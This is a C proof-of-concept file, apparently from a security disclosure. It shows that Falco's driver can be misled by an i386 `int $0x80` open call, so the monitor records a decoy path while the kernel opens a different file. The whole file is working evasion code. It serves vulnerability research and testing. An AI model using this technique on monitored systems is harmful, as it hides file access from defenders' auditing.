/* poc2_int80.c - a 64-bit process makes an i386 system call with `int $0x80`. The kernel uses the low
 * 32 bits of each argument register; Falco's driver follows all 64 bits.
 * Build: gcc -O1 -o poc2 poc2_int80.c
 *
 *   poc2 native <path>           open(<path>) through the normal 64-bit syscall instruction    (control)
 *   poc2 int80  <path> <decoy>   i386 open (number 5) through int $0x80. <path> is stored at address
 *                                0x10000000, <decoy> at 0x110000000 (the same address plus 4 GiB).
 *                                The register holds 0x110000000.
 */
#include "poc.h"
#include <sys/mman.h>
#include <sys/syscall.h>

#define LOW 0x10000000UL
#define HIGH (LOW + 0x100000000UL)

int main(int argc, char **argv) {
	if(argc < 3) {
		fprintf(stderr, "usage: see the comment at the top of the source\n");
		return 2;
	}
	if(!strcmp(argv[1], "native")) {
		report("native", argv[2], syscall(SYS_open, argv[2], O_RDONLY));
		return 0;
	}
	if(strcmp(argv[1], "int80") || argc < 4) {
		return 2;
	}
	int fl = MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE;
	char *lo = mmap((void *)LOW, 4096, PROT_READ | PROT_WRITE, fl, -1, 0);
	char *hi = mmap((void *)HIGH, 4096, PROT_READ | PROT_WRITE, fl, -1, 0);
	if(lo != (char *)LOW || hi != (char *)HIGH) {
		perror("mmap");
		return 1;
	}
	strncpy(lo, argv[2], 4095); /* what the kernel reads */
	strncpy(hi, argv[3], 4095); /* what the driver reads */

	long fd;
	/* eax = 5 (i386 open), ebx = path pointer, ecx = flags (O_RDONLY), edx = mode */
	__asm__ volatile("int $0x80"
	                 : "=a"(fd)
	                 : "a"(5L), "b"(HIGH), "c"(0L), "d"(0L)
	                 : "memory", "r8", "r9", "r10", "r11");
	printf("KERNEL int80    pid=%d register rbx=0x%lx: string there is \"%s\"; string at 0x%lx is \"%s\"\n",
	       getpid(),
	       HIGH,
	       hi,
	       LOW,
	       lo);
	report("int80", argv[2], fd);
	return 0;
}
